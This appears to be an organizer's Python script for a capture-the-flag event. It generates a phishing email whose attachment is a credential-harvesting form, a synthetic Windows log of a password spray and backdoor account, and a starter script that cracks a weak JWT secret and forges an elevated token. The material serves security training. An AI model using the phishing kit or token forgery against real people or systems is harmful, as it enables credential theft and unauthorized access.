"""
TinkerHub CTF - files for the extra challenges (board 25-28).

Regenerates every downloadable file for these challenges, deterministically,
straight into webapp/static/challenges/. Organizer-only script - not shown to
participants. Python standard library only.

    python3 extras/generate_all.py

Files written:
  payroll_update.eml      - Phish Tank (phishing email, harvest site hidden
                            in a Base64 HTML attachment)
  winlogon_events.jsonl   - Night Watch (Windows Security log export, one
                            JSON event per line)
  jwt_starter.py          - Forged Badge (crack a weak JWT secret with
                            wordlist.txt, then re-sign the badge)

File Clerk and Forged Badge themselves are routes in webapp/app.py.

All names, people and companies are fictional. Domains use the reserved
.example top-level domain and external IPs come from the documentation
ranges (198.51.100.0/24, 203.0.113.0/24), so none can belong to a real host.
"""
import base64
import datetime
import json
import os
import random
import textwrap

OUT_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "webapp", "static", "challenges")

# Phish Tank: the flag is flag{<host the stolen passwords are posted to>}.
PHISH_HARVEST_HOST = "tinkercorp-salary-check.example"
FLAG_PHISH = "flag{" + PHISH_HARVEST_HOST + "}"

# Night Watch: the flag is flag{<backdoor account the intruder created>}.
BACKDOOR_ACCOUNT = "helpdesk_adm1n"
FLAG_NIGHT_WATCH = "flag{" + BACKDOOR_ACCOUNT + "}"


def out_path(name):
    return os.path.join(OUT_DIR, name)


def write_text(name, text):
    with open(out_path(name), "w", encoding="utf-8", newline="\n") as f:
        f.write(text)
    print(f"wrote {os.path.normpath(out_path(name))}")


# --- 1. Phish Tank -------------------------------------------------------------

PHISH_ATTACHMENT = f"""\
<!DOCTYPE html>
<html>
<head>
  <meta charset="utf-8">
  <title>TinkerCorp Payroll - Verify Your Account</title>
  <!-- kit: payroll-v2.1 -->
</head>
<body style="font-family: Arial, sans-serif; background: #f2f4f7;">
  <div style="max-width: 380px; margin: 60px auto; background: #fff; padding: 28px; border-radius: 6px;">
    <img src="https://www.tinkercorp.example/static/img/logo.png" alt="TinkerCorp" width="160">
    <h2>Payroll account verification</h2>
    <p>Sign in with your TinkerCorp email and password to keep receiving
    your salary. Unverified accounts are paused at 5 PM today.</p>
    <form method="POST" action="https://{PHISH_HARVEST_HOST}/collect.php">
      <input type="hidden" name="src" value="mail-1117">
      <p><input type="email" name="email" placeholder="you@tinkercorp.example" style="width: 100%;"></p>
      <p><input type="password" name="password" placeholder="Password" style="width: 100%;"></p>
      <p><button type="submit">Verify now</button></p>
    </form>
    <p style="font-size: 11px; color: #888;">&copy; 2026 TinkerCorp Payroll Services.
    <a href="https://www.tinkercorp.example/privacy">Privacy</a></p>
  </div>
</body>
</html>
"""

PHISH_BODY = """\
Dear Employee,

Our payroll system is moving to a new provider this month. To make sure
your November salary is paid on time, every employee must verify their
salary account TODAY.

Please open the attached form (Payroll_Verification.html) and sign in with
your TinkerCorp email and password. Accounts that are not verified by
5 PM today will be paused until the next pay cycle.

This is an automated message. Do not call the IT helpdesk about it; they
are not part of the payroll migration.

Regards,
TinkerCorp Payroll Team
"""

PHISH_BOUNDARY = "----=_Part_1117_480213.1790000533"


def make_phish_challenge():
    attachment = base64.b64encode(PHISH_ATTACHMENT.encode()).decode()
    attachment = "\n".join(textwrap.wrap(attachment, 76))
    eml = f"""\
Return-Path: <bounce-7731@mailblast-relay.example>
Received: from mailblast-relay.example (unknown [198.51.100.23])
        by mx1.tinkercorp.example with ESMTP id 4F2A91C0E2
        for <anita.joseph@tinkercorp.example>; Tue, 17 Nov 2026 07:42:13 +0000
Received: from [10.0.0.5] (unknown [203.0.113.140])
        by mailblast-relay.example with ESMTPSA id 77b1f0;
        Tue, 17 Nov 2026 07:42:11 +0000
Authentication-Results: mx1.tinkercorp.example;
        spf=fail (mx1.tinkercorp.example: domain of bounce-7731@mailblast-relay.example
        does not designate 198.51.100.23 as permitted sender)
        smtp.mailfrom=mailblast-relay.example;
        dkim=none (message not signed);
        dmarc=fail (p=NONE) header.from=tlnkercorp.example
From: "TinkerCorp Payroll" <payroll@tlnkercorp.example>
Reply-To: <payroll.helpdesk.2291@quickmail.example>
To: "Anita Joseph" <anita.joseph@tinkercorp.example>
Subject: ACTION REQUIRED: Verify your salary account before 5 PM today
Date: Tue, 17 Nov 2026 07:42:09 +0000
Message-ID: <20261117074209.1117@mailblast-relay.example>
X-Mailer: MassMailer Pro 4.2
MIME-Version: 1.0
Content-Type: multipart/mixed; boundary="{PHISH_BOUNDARY}"

This is a multi-part message in MIME format.

--{PHISH_BOUNDARY}
Content-Type: text/plain; charset="utf-8"
Content-Transfer-Encoding: 7bit

{PHISH_BODY}
--{PHISH_BOUNDARY}
Content-Type: text/html; charset="utf-8"; name="Payroll_Verification.html"
Content-Disposition: attachment; filename="Payroll_Verification.html"
Content-Transfer-Encoding: base64

{attachment}

--{PHISH_BOUNDARY}--
"""
    write_text("payroll_update.eml", eml)


# --- 2. Night Watch ------------------------------------------------------------

COMPUTER = "TC-FS01.tinkercorp.local"
DAY = datetime.datetime(2026, 11, 21, tzinfo=datetime.timezone.utc)
STAFF = [
    "a.joseph", "b.thomas", "c.varghese", "d.pillai", "e.kurian", "f.rahman", "g.menon",
    "h.iyer", "j.mathew", "k.mercer", "l.george", "m.nambiar", "n.das", "o.brandt",
    "p.krishnan", "r.unni", "s.paul", "t.babu", "v.raj", "w.chacko",
]
ADMINS = {"o.brandt", "k.mercer"}
ATTACKER_IP = "198.51.100.66"
SPRAYED = ["administrator", "admin", "backup", "svc_backup", "test", "scanner", "guest"]
MESSAGES = {
    4624: "An account was successfully logged on.",
    4625: "An account failed to log on.",
    4634: "An account was logged off.",
    4672: "Special privileges assigned to new logon.",
    4720: "A user account was created.",
    4732: "A member was added to a security-enabled local group.",
}


def staff_ip(name):
    return f"10.20.{1 + STAFF.index(name) % 4}.{20 + STAFF.index(name)}"


def event(t, event_id, target, ip="-", logon_type=None, subject="-", group=None):
    e = {
        "TimeCreated": t.strftime("%Y-%m-%dT%H:%M:%SZ"),
        "EventID": event_id,
        "Computer": COMPUTER,
        "TargetUserName": target,
        "SubjectUserName": subject,
        "IpAddress": ip,
    }
    if logon_type is not None:
        e["LogonType"] = logon_type
    if group:
        e["GroupName"] = group
    e["Message"] = MESSAGES[event_id]
    return (t, e)


def at(h, m, s=0):
    return DAY + datetime.timedelta(hours=h, minutes=m, seconds=s)


def make_night_watch_challenge():
    rng = random.Random(2126)
    events = []

    # A normal office day: network logons to the file share, a few typos.
    for name in STAFF:
        ip = staff_ip(name)
        for _ in range(rng.randint(5, 9)):
            start = at(rng.randint(8, 17), rng.randint(0, 59), rng.randint(0, 59))
            if rng.random() < 0.12:
                for k in range(rng.randint(1, 2)):
                    events.append(event(start - datetime.timedelta(seconds=20 - 7 * k), 4625, name, ip, 3))
            events.append(event(start, 4624, name, ip, 3))
            if name in ADMINS:
                events.append(event(start + datetime.timedelta(seconds=1), 4672, name, "-", subject=name))
            events.append(event(start + datetime.timedelta(minutes=rng.randint(3, 50)), 4634, name, "-", 3))

    # Decoy 1: IT creates a real account for a new hire during office hours.
    events.append(event(at(11, 4, 12), 4624, "o.brandt", staff_ip("o.brandt"), 10))
    events.append(event(at(11, 4, 13), 4672, "o.brandt", "-", subject="o.brandt"))
    events.append(event(at(11, 6, 40), 4720, "p.menon", subject="o.brandt"))
    events.append(event(at(11, 6, 58), 4732, "p.menon", subject="o.brandt", group="Remote Desktop Users"))
    events.append(event(at(11, 9, 5), 4634, "o.brandt", "-", 10))

    # Decoy 2: a staff member on the VPN mistypes their password late at night.
    for k in range(3):
        events.append(event(at(23, 41, 5 + 9 * k), 4625, "s.paul", "10.20.9.14", 3))
    events.append(event(at(23, 41, 40), 4624, "s.paul", "10.20.9.14", 3))
    events.append(event(at(23, 58, 2), 4634, "s.paul", "-", 3))

    # Decoy 3: the backup job logs in every night, from the backup server.
    for h in (1, 4):
        events.append(event(at(h, 0, 3), 4624, "svc_backup", "10.20.0.8", 3))
        events.append(event(at(h, 0, 4), 4672, "svc_backup", "-", subject="svc_backup"))
        events.append(event(at(h, 22, 51), 4634, "svc_backup", "-", 3))

    # The intruder: a password spray over Remote Desktop, one hit, a backdoor.
    t = at(2, 9, 31)
    for _round in range(6):
        for name in SPRAYED:
            t += datetime.timedelta(seconds=rng.randint(2, 6))
            events.append(event(t, 4625, name, ATTACKER_IP, 10))
    hit = at(2, 16, 40)
    events.append(event(hit, 4624, "svc_backup", ATTACKER_IP, 10))
    events.append(event(hit + datetime.timedelta(seconds=1), 4672, "svc_backup", "-", subject="svc_backup"))
    events.append(event(at(2, 18, 7), 4720, BACKDOOR_ACCOUNT, subject="svc_backup"))
    events.append(event(at(2, 18, 31), 4732, BACKDOOR_ACCOUNT, subject="svc_backup", group="Administrators"))
    events.append(event(at(2, 19, 55), 4634, "svc_backup", "-", 10))

    events.sort(key=lambda pair: (pair[0], pair[1]["EventID"]))
    write_text("winlogon_events.jsonl", "".join(json.dumps(e) + "\n" for _, e in events))


# --- 3. Forged Badge starter -------------------------------------------------------

JWT_STARTER = '''\
"""
Forged Badge starter script. Python 3 standard library only.

Usage (wordlist.txt must be in the same folder):
    python3 jwt_starter.py <your badge token>

It shows what is inside your badge, tries every word in wordlist.txt as
the signing secret, and then prints a new badge signed with that secret.
Two things to do before it works:
  1. Fill in the one blank in find_secret().
  2. Change NEW_ROLE to the role you want.
"""
import base64
import hashlib
import hmac
import json
import sys

NEW_ROLE = "visitor"  # the role written into your forged badge


def b64url_decode(part):
    return base64.urlsafe_b64decode(part + "=" * (-len(part) % 4)).decode()


def b64url_encode(data):
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def sign(secret, signing_input):
    """HS256: an HMAC-SHA256 of 'header.payload', keyed with the secret."""
    mac = hmac.new(secret.encode(), signing_input.encode(), hashlib.sha256)
    return b64url_encode(mac.digest())


def find_secret(signing_input, signature):
    with open("wordlist.txt", encoding="utf-8") as f:
        for line in f:
            word = line.strip()
            # Sign the badge with this word. If the result matches the real
            # signature, this word is the server's secret.
            if sign(____, signing_input) == signature:
                return word
    return None


if len(sys.argv) != 2:
    sys.exit("usage: python3 jwt_starter.py <your badge token>")

header_b64, payload_b64, signature = sys.argv[1].strip().split(".")
signing_input = header_b64 + "." + payload_b64
print("Header: ", b64url_decode(header_b64))
print("Payload:", b64url_decode(payload_b64))

secret = find_secret(signing_input, signature)
if secret is None:
    sys.exit("No word in wordlist.txt matched. Check the blank and the token.")
print("Secret: ", secret)

payload = json.loads(b64url_decode(payload_b64))
payload["role"] = NEW_ROLE
new_payload_b64 = b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
new_signing_input = header_b64 + "." + new_payload_b64
print("New badge:")
print(new_signing_input + "." + sign(secret, new_signing_input))
'''


def make_jwt_starter():
    write_text("jwt_starter.py", JWT_STARTER)


if __name__ == "__main__":
    os.makedirs(OUT_DIR, exist_ok=True)
    make_phish_challenge()
    make_night_watch_challenge()
    make_jwt_starter()
